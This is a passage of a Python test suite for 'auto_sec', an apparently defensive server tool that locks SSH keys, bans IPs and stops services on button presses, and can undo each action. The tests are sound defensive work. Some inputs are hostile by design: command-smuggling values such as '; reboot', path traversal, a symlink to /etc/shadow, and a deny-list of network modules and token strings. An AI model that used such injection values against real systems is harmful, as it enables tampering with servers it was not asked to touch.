        code = lab.record("not_me")
        self.one(code)
        lab.write("/stub/ban-fails", "")
        r = lab.act("undo", code)
        self.assertEqual((r.returncode, r.stdout), (1, "fail2ban did not take the block of 203.0.113.5 off. To do it by hand: "
                                                    "fail2ban-client set sshd unbanip 203.0.113.5\n"))
        os.unlink(lab.path("/stub/ban-fails"))
        r = lab.act("undo", code)
        self.assertEqual((r.returncode, r.stdout, lab.read("/stub/banned")), (0, "The block of 203.0.113.5 was taken off (fail2ban, jail sshd).\n", b""))
        # which code: unknown, not a code, more than one
        self.assertEqual((lab.act("undo", "0" * 8).returncode, lab.act("undo", "0" * 8).stdout), (1, "No button with this code is on this server.\n"))
        for word in ("xyz", "1234567", "ABCDEF01", "0" * 33, "12345678; reboot", "../../etc"):
            r = lab.act("undo", word)
            self.assertEqual((r.returncode, r.stdout[:6]), (2, "usage:"), word)
        twin = "abcdef01" + "0" * 24, "abcdef01" + "1" * 24
        for one in twin:
            lab.write("/var/lib/auto-sec/act/%s.undo.json" % one, json.dumps({"v": 1, "code": one, "t": self.now, "keys": [], "ban": "", "unit": ""}))
        r = lab.act("undo", "abcdef01")
        self.assertEqual((r.returncode, r.stdout[:36]), (1, "More than one button begins with thi"))
        self.assertEqual(lab.act("undo", twin[0][:9]).stdout, "There was nothing to put back.\n")
        # other words than the three commands
        for args in (["stop", "ssh.service"], ["run", "x"], ["undo"], ["list", "x"], ["kill", "1"]):
            self.assertEqual(lab.act(*args).returncode, 2, args)
        self.assertIn("auto-sec-act - auto_sec's buttons: the program that acts.", lab.act("--help").stdout)

    def test_one_run_at_a_time_and_a_run_has_a_time_limit(self):
        """two auto-sec-act never work at the same time (a lock); a run that has used up its time begins no new order and leaves it for the next run"""
        lab = self.lab
        lab.order(lab.record("stop_unit"), ts=self.now)
        fd = os.open(os.path.join(lab.own, "lock"), os.O_WRONLY | os.O_CREAT, 0o600)
        fcntl.flock(fd, fcntl.LOCK_EX)                     # another auto-sec-act (an undo, say) is at work
        p = subprocess.Popen([sys.executable, "-I", ACT, "--root", lab.root, "run"], stderr=subprocess.PIPE, text=True)
        try:
            time.sleep(1.5)
            self.assertEqual((p.poll(), lab.tools(), len(lab.orders())), (None, [], 1))        # it waits, and has touched nothing
            os.close(fd)                                   # the other one is done
            self.assertEqual(p.wait(timeout=30), 0)
        finally:
            if p.poll() is None:
                p.kill()
            p.communicate()
        self.assertEqual((len(lab.tools()), len(lab.results()), lab.orders()), (3, 1, []))
        # the unit ends a run after 300 seconds: a run begins no new order after 120, and none is lost
        codes = [lab.record("stop_unit", unit="job%d.service" % n) for n in range(3)]
        for code in codes:
            lab.order(code, ts=self.now)
        real = act.RUN_TIME
        act.RUN_TIME = -1
        try:
            self.assertEqual((act.cmd_run(), len(lab.orders()), lab.tools()), (0, 3, []))
        finally:
            act.RUN_TIME = real
        self.assertEqual((act.cmd_run(), lab.orders(), len(lab.results())), (0, [], 3))
        self.assertEqual((act.RUN_TIME, act.ORDER_TIME, act.ORDERS_RUN, act.ORDER_FRESH), (120, 150, 20, 600))

    def test_what_is_kept_and_for_how_long(self):
        """the list of what was done is kept for 30 days and stays small; the marks of used buttons go after 30 days"""
        lab = self.lab
        old = time.time() - 31 * 86400
        lab.write("/var/lib/auto-sec/act/done.log", "%s  00000000  stop_unit  by 1  old\n%s  11111111  stop_unit  by 1  newer\n"
                  % (mod.stamp(old), mod.stamp(time.time() - 86400)))
        for name in ("a" * 32 + ".done", "a" * 32 + ".undo.json", "b" * 32 + ".done", "notes.txt"):
            path = lab.write("/var/lib/auto-sec/act/" + name, "{}")
            if name[0] != "b":
                os.utime(path, (old, old))
        self.one(lab.record("stop_unit"))
        self.assertEqual([line.split("  ")[1] for line in lab.done_log()][:1], ["11111111"])
        self.assertEqual(len(lab.done_log()), 2)
        left = os.listdir(lab.own)
        self.assertEqual(("a" * 32 + ".done" in left, "a" * 32 + ".undo.json" in left, "b" * 32 + ".done" in left, "notes.txt" in left),
                         (False, False, True, True))
        # no more than 2000 lines
        lab.write("/var/lib/auto-sec/act/done.log", "".join("%s  %08d  x  by 1  y\n" % (mod.stamp(time.time()), n) for n in range(2500)))
        self.one(lab.record("stop_unit"))
        self.assertEqual((len(lab.done_log()), lab.done_log()[0].split("  ")[1]), (2000, "00000501"))


class TestKeys(Base):
    """Locking a key: how a line of a key file is read, and what happens to the file."""
    MARK = b"# auto_sec locked this key (2026-12-03 14:07:31 UTC, button 0123abcd): "
    CODE = "0123abcd" * 4
    PATH = "/root/.ssh/authorized_keys"

    def fps(self, line):
        return [fp for fp, _whole in act.keys_on(line if isinstance(line, bytes) else line.encode("latin-1"))]

    def whole(self, line):
        return any(whole for _fp, whole in act.keys_on(line if isinstance(line, bytes) else line.encode("latin-1")))

    def lock(self, user="root", fp=FP_A):
        """Lock a key the way the actor does. Returns (what it says, what it wrote down for undo)."""
        said, undo = [], {"v": 1, "code": self.CODE, "keys": [], "ban": "", "unit": ""}
        act.lock_key(user, fp, self.CODE, undo, said)
        return said, undo

    def mark(self, data):
        """The words the actor put in front of a locked line (with the time of the lock)."""
        m = re.search(rb"# auto_sec locked this key \(20[0-9-]{8} [0-9:]{8} UTC, button 0123abcd\): ", data)
        self.assertIsNotNone(m, data[:200])
        return m.group(0)

    def test_how_a_key_line_is_read(self):
        """a key line as the SSH server reads it: at the start or behind the options, quotes and all; the fingerprint is the one ssh-keygen prints"""
        blob_a, blob_b, blob_c = KEY_A.split()[1], KEY_B.split()[1], KEY_C.split()[1]
        self.assertEqual(act.keys_on(KNOWN_KEY.encode()), [(KNOWN_FP, True)])
        for line in (KEY_A, "  \t " + KEY_A, KEY_A.replace(" ", "\t"), KEY_A + "\r", "ssh-ed25519 " + blob_a, "ssh-ed25519 %s\r" % blob_a,
                     "ssh-ed25519 %s\r%s comment" % (blob_a[:20], blob_a[20:]),        # the SSH server skips such white space
                     "ssh-ed25519 %s\0the rest is not read" % blob_a,
                     'no-pty,command="echo hi there" ' + KEY_A, 'command="echo \\"a b\\", c",from="203.0.113.0/24" ' + KEY_A,
                     'environment="A=ssh-rsa AAAA" ' + KEY_A, "cert-authority " + KEY_A, "restrict\t" + KEY_A + " " + KEY_B):
            self.assertIn(FP_A, self.fps(line), line)
            self.assertTrue(self.whole(line), line)
        for line in ("", "   ", "\r", "# " + KEY_A, "#" + KEY_A, "   # " + KEY_A, "ssh-ed25519", "ssh-ed25519 ",
                     "ssh-ed25519 !!!notbase64!!! x", blob_a, "ssh-ed25519 %s" % blob_a[:-4], "ssh-ed25519 %sAAAA" % blob_a,
                     'command="echo ssh-ed25519 %s" %s' % (blob_a, KEY_B),               # a decoy inside the options
                     KEY_B + " " + blob_a, KEY_B + " ssh-ed25519 " + blob_a,              # ... and in the comment
                     'command="never closed ' + KEY_A, "\0" + KEY_A, "ssh-ed25519 \0" + blob_a):
            self.assertNotIn(FP_A, self.fps(line), line)
        self.assertEqual(self.fps('command="echo ssh-ed25519 %s" %s' % (blob_a, KEY_B))[-1], FP_B)
        # base64 without its "=" at the end is taken too (KEY_C's ends in one)
        self.assertTrue(blob_c.endswith("=") and not blob_c.endswith("=="))
        self.assertEqual(self.fps("ecdsa-sha2-nistp256 " + blob_c.rstrip("=")), [FP_C])
        # every key type the list names, with a key of that type behind it, is a whole key line
        for kind in act.KEY_TYPES:
            line, fp = made_key(kind.decode(), 40)
            self.assertEqual(act.keys_on(line.encode()), [(fp, True)], kind)
        # An RSA key whose numbers have zero bytes in front is the same key for the SSH server
        # (it strips them, and its fingerprint is that of the plain form). Every such line is
        # that key here too: a copy written like this must not stay open when the key is locked.

        def rsa(e, n):
            return b"ssh-rsa " + base64.b64encode(b"".join(len(x).to_bytes(4, "big") + x for x in (b"ssh-rsa", e, n)))
        big = bytes(range(200, 256)) * 4
        plain = rsa(b"\x01\x00\x01", b"\x00" + big)
        fp = "SHA256:" + base64.b64encode(hashlib.sha256(base64.b64decode(plain.split()[1])).digest()).decode().rstrip("=")
        forms = (plain, rsa(b"\x00\x00\x01\x00\x01", b"\x00\x00\x00" + big), rsa(b"\x00\x01\x00\x01", b"\x00" + big))
        for form in forms:
            self.assertEqual(act.keys_on(form + b" a comment"), [(fp, True)])
        new, changed, left = act.lock_in(b"\n".join(forms) + b"\n" + KEY_A.encode() + b"\n", fp, b"# locked: ")
        self.assertEqual((len(changed), left, new.count(b"# locked: ssh-rsa ")), (3, 1, 3))
        # (a number that would be negative is no key for the SSH server: such a line is not that key)
        self.assertNotEqual(act.keys_on(rsa(b"\x01\x00\x01", big))[0][0], fp)
        # the other kinds of key have one form only: their bytes are taken as they are
        self.assertEqual(act.canonical(base64.b64decode(blob_a)), base64.b64decode(blob_a))
        self.assertEqual(act.canonical(b"\x00\x00\x00\x07ssh-rsa\x00\x00"), b"\x00\x00\x00\x07ssh-rsa\x00\x00")
        # A line that holds the key but would not let anybody in (the type in front is wrong, or
        # no name OpenSSH takes) is locked all the same, and does not count as a key that is left.
        for line in ("ssh-rsa " + blob_a, "ed25519 " + blob_a, "ED25519 " + blob_a, "x " + blob_a):
            self.assertEqual((self.fps(line), self.whole(line)), ([FP_A], False), line)
        self.assertFalse(self.whole("ssh-ed25519 " + base64.b64encode(b"junk").decode()))
        # (a key that stands where the comment goes is taken for the line's key too: the line is then locked for either)
        self.assertEqual(self.fps("ssh-rsa %s %s" % (blob_b, blob_a)), [FP_B, FP_A])

    def test_the_bytes_of_a_locked_file(self):
        """the matching lines get the words in front, and every other byte stays: CRLF, a missing last line end, blank lines, comments"""
        mark, a, b, known = self.MARK, KEY_A.encode(), KEY_B.encode(), KNOWN_KEY.encode()
        opts = b'no-pty,command="/bin/true x, y" '
        data = b"# keys of root\r\n" + known + b"\n" + opts + a + b"\r\n\n" + b + b"\n   \n" + a      # the key twice; no last line end
        new, changed, left = act.lock_in(data, FP_A, mark)
        self.assertEqual(new, b"# keys of root\r\n" + known + b"\n" + mark + opts + a + b"\r\n\n" + b + b"\n   \n" + mark + a)
        self.assertEqual(changed, [(mark + opts + a + b"\r", opts + a + b"\r"), (mark + a, a)])
        self.assertEqual(left, 2)                              # the known key and key B can still log in
        self.assertEqual(act.unlock_in(new, changed), (data, 2))
        self.assertEqual(act.lock_in(new, FP_A, mark), (new, [], 2))       # a locked line is a comment: nothing more to lock
        self.assertEqual(act.lock_in(data, FP_C, mark), (data, [], 4))     # a key that is not in the file: not a byte changes
        self.assertEqual(act.lock_in(b"", FP_A, mark), (b"", [], 0))
        self.assertEqual(act.lock_in(a + b"\n", FP_A, mark), (mark + a + b"\n", [(mark + a, a)], 0))
        self.assertEqual(act.lock_in(a + b"\nssh-rsa notakey\n# " + b + b"\nx " + b.split()[1] + b"\n", FP_A, mark)[2], 0)
        # undo: only a line that is still the locked form, byte for byte
        for other in (new.replace(b"button 0123abcd", b"button 0123abce"), new.replace(mark, mark[:-1]), new.replace(mark, b" " + mark),
                      new.replace(mark, b""), new.replace(a, a + b" edited")):
            self.assertEqual(act.unlock_in(other, changed), (other, 0))
        self.assertEqual(act.unlock_in(new + b" edited by hand", changed)[1], 1)       # the last line was changed: the other one goes back
        self.assertEqual(self.MARK, (act.LOCKED % ("2026-12-03 14:07:31 UTC", "0123abcd")).encode())

    def test_the_file_is_written_anew_with_its_owner_and_mode(self):
        """the new file is written next to the old one and renamed over it: same owner and mode, nothing left behind, and what undo needs is written down first"""
        data = (b"# root's keys\r\n" + KNOWN_KEY.encode() + b"\r\n" + b'from="203.0.113.0/24",command="/usr/bin/true a b" '
                + KEY_A.encode() + b"\r\n\r\n" + KEY_B.encode() + b"\n" + KEY_A.encode())
        full = self.lab.write(self.PATH, data, 0o640)
        before = os.stat(full)
        said, undo = self.lock()
        self.assertEqual(said, ["The key was locked: 2 lines in /root/.ssh/authorized_keys."])
        after = os.stat(full)
        self.assertEqual((stat.S_IMODE(after.st_mode), after.st_uid, after.st_gid), (0o640, before.st_uid, before.st_gid))
        self.assertNotEqual((after.st_dev, after.st_ino), (before.st_dev, before.st_ino))
        got = self.lab.read(self.PATH)
        mark = self.mark(got)
        self.assertEqual(got, b"# root's keys\r\n" + KNOWN_KEY.encode() + b"\r\n" + mark
                         + b'from="203.0.113.0/24",command="/usr/bin/true a b" ' + KEY_A.encode() + b"\r\n\r\n" + KEY_B.encode()
                         + b"\n" + mark + KEY_A.encode())
        self.assertEqual(os.listdir(self.lab.path("/root/.ssh")), ["authorized_keys"])
        self.assertEqual(len(undo["keys"]), 1)
        pairs = [(base64.b64decode(x), base64.b64decode(y)) for x, y in undo["keys"][0]["lines"]]
        self.assertEqual(act.unlock_in(got, pairs), (data, 2))
        self.assertEqual(load(os.path.join(self.lab.own, self.CODE + ".undo.json")), undo)     # on the disk before the file changed
        self.assertEqual(self.lab.tools(), [["sshd", "-T", "-C", "user=root,host=localhost,addr=127.0.0.1"]])
        # the same key again: nothing to lock, and the file is not even written
        again = os.stat(full)
        said, undo = self.lock()
        self.assertEqual((said, undo["keys"], os.stat(full).st_ino), (["The key was not found in root's key files. It was NOT locked."], [], again.st_ino))

    def test_which_files_and_what_is_left(self):
        """every key file of the account and no other account's; the sentence when no key is left that can log in"""
        lab = self.lab
        none_left = "No key that can log in as root is left in its key files: if this locked you out, your provider's console is the way in."
        lab.write(self.PATH, KEY_A + "\n", 0o600)
        lab.write("/root/.ssh/authorized_keys2", KEY_B + "\n" + KEY_A + " the same key again\n", 0o600)
        lab.write("/home/deploy/.ssh/authorized_keys", KEY_A + "\n", 0o600)
        said, undo = self.lock()
        self.assertEqual(said, ["The key was locked: 1 line in /root/.ssh/authorized_keys.",
                                "The key was locked: 1 line in /root/.ssh/authorized_keys2."])      # key B is left: no more to say
        self.assertEqual([(e["user"], e["fp"], e["path"], len(e["lines"])) for e in undo["keys"]],
                         [("root", FP_A, "/root/.ssh/authorized_keys", 1), ("root", FP_A, "/root/.ssh/authorized_keys2", 1)])
        self.assertEqual(lab.read("/home/deploy/.ssh/authorized_keys"), (KEY_A + "\n").encode())
        # the last key of the account
        said, _undo = self.lock(fp=FP_B)
        self.assertEqual(said, ["The key was locked: 1 line in /root/.ssh/authorized_keys2.", none_left])
        # a line that only looks like a key does not count as one that is left
        lab.write(self.PATH, KEY_A + "\nssh-rsa AAAAnotakey\n# " + KEY_B + "\n", 0o600)
        os.unlink(lab.path("/root/.ssh/authorized_keys2"))
        self.assertEqual(self.lock()[0], ["The key was locked: 1 line in /root/.ssh/authorized_keys.", none_left])
        # not found: said plainly, and the file is as it was
        before = lab.read(self.PATH)
        self.assertEqual(self.lock(fp=FP_C)[0], ["The key was not found in root's key files. It was NOT locked."])
        self.assertEqual(lab.read(self.PATH), before)
        # no key file at all, and an account nobody knows
        os.unlink(lab.path(self.PATH))
        self.assertEqual(self.lock()[0], ["The key was not found in root's key files. It was NOT locked."])
        self.assertEqual(self.lock(user="ghost")[0], ["The account ghost does not exist on this server. No key was locked."])

    def test_links_and_files_that_are_left_alone(self):
        """only a plain file of the account or of root, at most 1 MiB; a link only to a name in the same folder; no link on the way to the folder"""
        lab = self.lab
        ssh = lab.path("/root/.ssh")
        gone = "The key was not found in root's key files. It was NOT locked."
        key = (KEY_A + "\n").encode()

        def alone(why, user="root", path=self.PATH):
            return ["%s was left alone: %s." % (path, why), "The key was not found in %s's key files. It was NOT locked." % user]
        # a link to a name in the same folder: the file it names is written anew, the link stays
        lab.write("/root/.ssh/keys.real", key, 0o600)
        os.symlink("keys.real", os.path.join(ssh, "authorized_keys"))
        self.assertEqual(self.lock()[0][0], "The key was locked: 1 line in /root/.ssh/authorized_keys.")
        self.assertEqual((os.readlink(os.path.join(ssh, "authorized_keys")), lab.read("/root/.ssh/keys.real").startswith(b"# auto_sec locked")),
                         ("keys.real", True))
        # a link that leads out of the folder, in any way it can be written: not followed
        lab.write("/root/elsewhere", key)
        lab.write("/root/.ssh/sub/keys", key)
        lab.write("/root/.ssh/keys.real", key, 0o600)
        for target in ("../elsewhere", lab.path("/root/elsewhere"), "/etc/shadow", "sub/keys", "./keys.real", "sub/../keys.real", "..", "."):
            os.unlink(os.path.join(ssh, "authorized_keys"))
            os.symlink(target, os.path.join(ssh, "authorized_keys"))
            self.assertEqual(self.lock()[0], alone("it is a link that leads out of its folder"), target)
        self.assertEqual((lab.read("/root/elsewhere"), lab.read("/root/.ssh/sub/keys"), lab.read("/root/.ssh/keys.real")), (key, key, key))
        # a link to a link, and a link to nothing
        os.unlink(os.path.join(ssh, "authorized_keys"))
        os.symlink("keys.real", os.path.join(ssh, "hop"))
        os.symlink("hop", os.path.join(ssh, "authorized_keys"))
        self.assertEqual(self.lock()[0], alone("it is not a plain file"))
        os.unlink(os.path.join(ssh, "authorized_keys"))
        os.symlink("nothing-here", os.path.join(ssh, "authorized_keys"))
        self.assertEqual(self.lock()[0], [gone])
        os.unlink(os.path.join(ssh, "authorized_keys"))
        # a folder or a pipe where the file should be: no hanging, no reading
        os.mkdir(os.path.join(ssh, "authorized_keys"))
        self.assertEqual(self.lock()[0], alone("it is not a plain file"))
        os.rmdir(os.path.join(ssh, "authorized_keys"))
        os.mkfifo(os.path.join(ssh, "authorized_keys"))
        began = time.time()
        self.assertEqual(self.lock()[0], alone("it is not a plain file"))
        self.assertLess(time.time() - began, 5)
        os.unlink(os.path.join(ssh, "authorized_keys"))
        # too big: one byte more than 1 MiB is left alone, 1 MiB is not
        lab.write(self.PATH, key + b"#" * ((1 << 20) - len(key) + 1), 0o600)
        self.assertEqual(self.lock()[0], alone("it is larger than 1 MiB"))
        lab.write(self.PATH, key + b"#" * ((1 << 20) - len(key)), 0o600)
        self.assertEqual(self.lock()[0][0], "The key was locked: 1 line in /root/.ssh/authorized_keys.")
        # a file that belongs to another account (the account "other" has a number of its own in the lab;
        # whoever runs these tests as root owns every file as root, and root's files are taken)
        lab.write("/home/other/.ssh/authorized_keys", key, 0o600)
        if os.getuid() not in (0, 54321):
            self.assertEqual(self.lock(user="other")[0], alone("it belongs to another account", "other", "/home/other/.ssh/authorized_keys"))
            self.assertEqual(lab.read("/home/other/.ssh/authorized_keys"), key)
        # the folder itself is a link: an account can point its .ssh anywhere, also at root's
        os.rename(ssh, lab.path("/root/realssh"))
        lab.write("/root/realssh/authorized_keys", key, 0o600)
        for target in ("realssh", lab.path("/root/realssh"), "../root/realssh"):
            os.symlink(target, ssh)
            why = "a folder on the way to it is a link, or cannot be opened"
            self.assertEqual(self.lock()[0], [alone(why)[0], alone(why, path="/root/.ssh/authorized_keys2")[0], gone], target)
            os.unlink(ssh)
        self.assertEqual(lab.read("/root/realssh/authorized_keys"), key)
        # the home folder itself may be reached through a link: the system's own names are taken as they are
        with open(lab.path("/etc/passwd"), "a") as fh:
            fh.write("linked:x:%d:%d::/home/linked:/bin/sh\n" % (os.getuid(), os.getgid()))
        lab.write("/srv/homes/linked/.ssh/authorized_keys", key, 0o600)
        os.symlink("../srv/homes/linked", lab.path("/home/linked"))
        self.assertEqual(self.lock(user="linked")[0][0], "The key was locked: 1 line in /home/linked/.ssh/authorized_keys.")
        self.assertTrue(lab.read("/srv/homes/linked/.ssh/authorized_keys").startswith(b"# auto_sec locked"))
        # the file changes while the lock is being written: the new file is thrown away, and it is said
        os.mkdir(ssh)
        full = lab.write(self.PATH, key, 0o600)
        real = act.lock_in

        def slow(data, fp, mark):
            out = real(data, fp, mark)
            with open(full, "ab") as fh:
                fh.write(b"# somebody else was here\n")
            return out
        act.lock_in = slow
        try:
            said = self.lock()[0]
        finally:
            act.lock_in = real
        self.assertEqual(said, ["/root/.ssh/authorized_keys could not be written: the key was NOT locked there.", gone])
        self.assertEqual((lab.read(self.PATH), os.listdir(ssh)), (key + b"# somebody else was here\n", ["authorized_keys"]))

    def test_the_key_files_the_ssh_server_names(self):
        """sshd -T names the key files (AuthorizedKeysFile, with %h, %u, %U and %%); when it cannot be asked, the two usual files"""
        lab, me = self.lab, os.getuid()
        self.assertEqual(act.key_files("root", "/root", me), ["/root/.ssh/authorized_keys", "/root/.ssh/authorized_keys2"])
        self.assertEqual(lab.tools(), [["sshd", "-T", "-C", "user=root,host=localhost,addr=127.0.0.1"]])
        lab.write("/stub/sshd-T", "port 22\nauthorizedkeysfile .ssh/authorized_keys /etc/ssh/keys/%u %h/.ssh/extra%%keys /srv/keys/%U.pub "
                                  "%x/odd none .ssh/authorized_keys %h/../etc/ssh/other\npasswordauthentication no\n")
        self.assertEqual(act.key_files("root", "/root", me), ["/root/.ssh/authorized_keys", "/etc/ssh/keys/root", "/root/.ssh/extra%keys",
                                                              "/srv/keys/%d.pub" % me, "/etc/ssh/other"])
        self.assertEqual(act.key_files("deploy", "/home/deploy/", 1000)[:2], ["/home/deploy/.ssh/authorized_keys", "/etc/ssh/keys/deploy"])
        # a key file outside the home: found, and locked
        lab.write("/etc/ssh/keys/root", KEY_A + "\n", 0o644)
        lab.write("/root/.ssh/authorized_keys", KNOWN_KEY + "\n", 0o600)
        self.assertEqual(self.lock()[0], ["The key was locked: 1 line in /etc/ssh/keys/root."])
        self.assertEqual(stat.S_IMODE(os.stat(lab.path("/etc/ssh/keys/root")).st_mode), 0o644)
        # ... but not through a link on the way
        os.rename(lab.path("/etc/ssh/keys"), lab.path("/etc/ssh/keys.real"))
        lab.write("/etc/ssh/keys.real/root", KEY_A + "\n", 0o644)
        os.symlink("keys.real", lab.path("/etc/ssh/keys"))
        self.assertEqual(self.lock()[0][0], "/etc/ssh/keys/root was left alone: a folder on the way to it is a link, or cannot be opened.")
        # the SSH server reads no key file at all, or more than this program looks at
        lab.write("/stub/sshd-T", "authorizedkeysfile none\n")
        self.assertEqual(act.key_files("root", "/root", me), [])
        lab.write("/stub/sshd-T", "authorizedkeysfile " + " ".join(".ssh/k%d" % n for n in range(12)) + "\n")
        self.assertEqual(act.key_files("root", "/root", me), ["/root/.ssh/k%d" % n for n in range(8)])
        self.assertEqual(self.lock(fp=FP_C)[0], ["The key was not found in root's key files. It was NOT locked."])


class TestSplit(Base):
    """The three programs are kept apart: what each one writes, what each one can start, who has the network."""

    def test_the_listener_writes_only_into_its_two_folders(self):
        """every file the listener opens for writing, makes, renames or removes is in the folder of the orders or in its own; it changes no record"""
        lab = self.lab
        code = lab.record()
        other = lab.record(msg=4712)
        lab.write("/var/lib/auto-sec/act/%s.done" % other, "x\n")
        before, records = lab.tree(), {c: lab.read("/var/lib/auto-sec/detect/actions/%s.json" % c) for c in (code, other)}
        touched = []
        real = {name: getattr(os, name) for name in ("open", "replace", "rename", "unlink", "utime", "mkdir", "rmdir", "remove",
                                                     "symlink", "link", "truncate", "chmod", "chown")}
        real_open = open

        def spy(name):
            def call(path, *args, **kwargs):
                if name != "open" or args[0] & (os.O_WRONLY | os.O_RDWR | os.O_CREAT | os.O_TRUNC | os.O_APPEND):
                    touched.append(path)
                    if name in ("replace", "rename", "symlink", "link"):
                        touched.append(args[0])
                return real[name](path, *args, **kwargs)
            return call

        def open_spy(path, mode="r", *args, **kwargs):
            if set(mode) & set("wax+"):
                touched.append(path)
            return real_open(path, mode, *args, **kwargs)
        for name in real:
            setattr(os, name, spy(name))
        mod.open = open_spy
        try:
            lis = lab.listener()
            for data, more in (("a:" + code, {}), ("n:" + code, {}), ("a:" + code, {}), ("y:" + code, {}), ("y:" + code, {}),
                               ("a:" + code, {"who": OTHER}), ("a:" + code, {"chat": -5}), ("a:" + other, {"mid": 4712}),
                               ("a:" + "0" * 32, {}), ("junk", {}), ("a:" + code, {"mid": 9})):
                lab.press(lis, data, **more)
            lab.replies["getUpdates"] = [(True, [lab.update("a:" + code), {"update_id": 900, "message": {}}]), failed(409), failed(500)]
            for _ in range(4):
                lis.poll()
                lis.save()
            mod.touch(mod.LISTEN + "/alive")
        finally:
            for name in real:
                setattr(os, name, real[name])
            del mod.open
        self.assertGreater(len(touched), 10)
        inside = (lab.listen + "/", lab.orders_dir + "/")
        self.assertEqual([p for p in touched if not (isinstance(p, str) and p.startswith(inside))], [])
        self.assertTrue(any(p.startswith(inside[0]) for p in touched) and any(p.startswith(inside[1]) for p in touched))
        after = lab.tree()
        changed = sorted(k for k in set(before) | set(after) if before.get(k) != after.get(k))
        self.assertEqual([k for k in changed if not k.startswith(("/var/spool/auto-sec/orders/", "/var/lib/auto-sec/detect/listen/"))], [])
        self.assertEqual(sorted(k.rsplit("/", 1)[0] for k in changed if k.endswith((".ord", "state.json", "alive"))),
                         ["/var/lib/auto-sec/detect/listen", "/var/lib/auto-sec/detect/listen", "/var/spool/auto-sec/orders"])
        self.assertEqual({c: lab.read("/var/lib/auto-sec/detect/actions/%s.json" % c) for c in (code, other)}, records)
        self.assertEqual(os.listdir(lab.queue), [])
        # and these are the two folders its unit lets it write, and no other
        with open(os.path.join(FILES, "auto-sec-buttons.service"), encoding="utf-8") as fh:
            paths = [ln for ln in fh.read().split("\n") if ln.startswith("ReadWritePaths=")]
        self.assertEqual(paths, ["ReadWritePaths=%s %s/%s" % (mod.ORDERS, mod.STATE, mod.LISTEN)])
        self.assertEqual(paths, ["ReadWritePaths=/var/spool/auto-sec/orders /var/lib/auto-sec/detect/listen"])

    def test_an_order_says_which_button_and_nothing_else(self):
        """what a button does comes from the sender's record: an order cannot make "Not me" stop a service, and words in an order are never read as an action"""
        lab = self.lab
        lab.clock.t = time.time()
        lab.session(12)
        code = lab.record("not_me", method="console", rhost="")
        fine = b"v=1\0code=" + code.encode() + b"\0by=111111111\0name=Alex\0ts=%d\0end=1\0" % time.time()
        for extra in (b"kind=stop_unit\0unit=ssh.service\0", b"unit=web.service\0", b"act=stop_unit\0", b"fp=" + FP_A.encode() + b"\0",
                      b"user=deploy\0pid=1\0", b"rhost=198.51.100.1\0", b"cmd=systemctl stop ssh\0"):
            lab.order("", raw=fine.replace(b"end=1\0", extra + b"end=1\0"))
        lab.order("", raw=fine.replace(b"name=Alex", b"name=stop ssh.service; reboot"))
        r = lab.act("run")
        self.assertEqual(r.returncode, 0, r.stderr)
        told = lab.results()
        # one order was a whole order (the one with the odd name): the record's own action, and the name is only shown
        self.assertEqual(len(told), 1)
        self.assertTrue(told[0][1].split("\n")[1].startswith("Pressed by stop ssh.service; reboot (Telegram account 111111111) at "))
        self.assertEqual(told[0][1].split("\n")[2:], ["- The login was ended (session 12)."])
        self.assertEqual([t[:2] for t in lab.tools()], [["loginctl", "list-sessions"], ["loginctl", "show-session"],
                                                        ["loginctl", "terminate-session"]])
        self.assertEqual(len([line for line in lab.done_log() if "dropped: not a readable order" in line]), 7)

    def test_who_can_start_what(self):
        """the sender and the listener start no tool that acts; the watcher starts one tool and only asks it; only auto-sec-act stops, ends and blocks"""
        def starts(path):
            with open(path, encoding="utf-8") as fh:
                tree = ast.parse(fh.read())
            out = []
            for node in ast.walk(tree):
                if isinstance(node, ast.Call) and isinstance(node.func, ast.Attribute) and isinstance(node.func.value, ast.Name) \
                        and node.func.value.id in ("subprocess", "os") and (
                            node.func.value.id == "subprocess" or node.func.attr.startswith(("system", "popen", "exec", "spawn", "posix_spawn", "kill", "fork"))):
                    out.append(ast.unparse(node.func) + "(" + ast.unparse(node.args[0]) + ")")
            return sorted(out)
        self.assertEqual(starts(DETECT), ["subprocess.Popen(journal_args(cursor))", "subprocess.run([tool('systemctl'), 'is-active', unit])",
                                          "subprocess.run([tool('systemctl'), 'is-system-running'])"])       # as in 0.8: it only asks
        self.assertEqual(starts(ACT), ["subprocess.run([path] + list(args))"])
        with open(DETECT, encoding="utf-8") as fh:
            src = fh.read()
        for word in ("loginctl", "terminate-session", "fail2ban-client", "banip", "authorized_keys", "os.kill", "killpg", "sshd -T",
                     '"stop"', "import pwd"):
            self.assertNotIn(word, src, word)

    def test_the_acting_program_has_no_network(self):
        """auto-sec-act imports nothing that can open a connection, reads no token, and its unit denies every IP address"""
        with open(ACT, encoding="utf-8") as fh:
            src = fh.read()
        tree = ast.parse(src)
        imported = set()
        for node in ast.walk(tree):
            if isinstance(node, ast.Import):
                imported.update(a.name.split(".")[0] for a in node.names)
            elif isinstance(node, ast.ImportFrom):
                imported.add((node.module or "").split(".")[0])
        self.assertEqual(sorted(imported), ["base64", "configparser", "errno", "fcntl", "fnmatch", "hashlib", "ipaddress", "json", "os",
                                            "pwd", "re", "stat", "subprocess", "sys", "time"])
        for word in ("socket", "urllib", "http", "ssl", "ftplib", "smtplib", "telegram_bot_token", "api_base", "api.telegram.org",
                     "__import__", "importlib", "ctypes"):
            self.assertNotIn(word, src, word)
        with open(os.path.join(FILES, "auto-sec-act.service"), encoding="utf-8") as fh:
            self.assertIn("IPAddressDeny=any", fh.read().split("\n"))
        # it reads the settings file (the quiet keys are in it), and takes these values from it and no other
        self.assertEqual(sorted(set(re.findall(r'(?<![.\w])get\("([a-z_]+)"\)', src))),
                         ["block", "buttons", "never_lock", "never_stop", "quiet_ssh_keys"])


class TestStatic(unittest.TestCase):
    """The new program and the three new unit files, read as text."""

    def setUp(self):
        with open(ACT, encoding="utf-8") as fh:
            self.src = fh.read()
        self.tree = ast.parse(self.src, filename=ACT, feature_version=(3, 10))

    def test_the_header_and_the_syntax(self):
        """auto-sec-act and auto-sec-detect: lines 1 and 2, Python 3.10 syntax, plain ASCII, no CR, a docstring that says what it is and what it cannot do"""
        for path, words in ((ACT, ("Limits, said plainly", "Trust:", "--root DIR is for the tests only", "run", "undo CODE", "list",
                                   "never sends a signal", "never from the order", "at most once")),
                            (DETECT, ("Limits, said plainly", "Trust:", "--root DIR is for the tests only", "listen", "Buttons (0.9",
                                      "kept apart on purpose"))):
            with open(path, encoding="utf-8") as fh:
                src = fh.read()
            lines = src.split("\n")
            self.assertEqual((lines[0], lines[1]), ("#!/usr/bin/python3 -I", HEADER_PY), path)
            self.assertTrue(src.endswith("\n"))
            self.assertNotIn("\r", src)
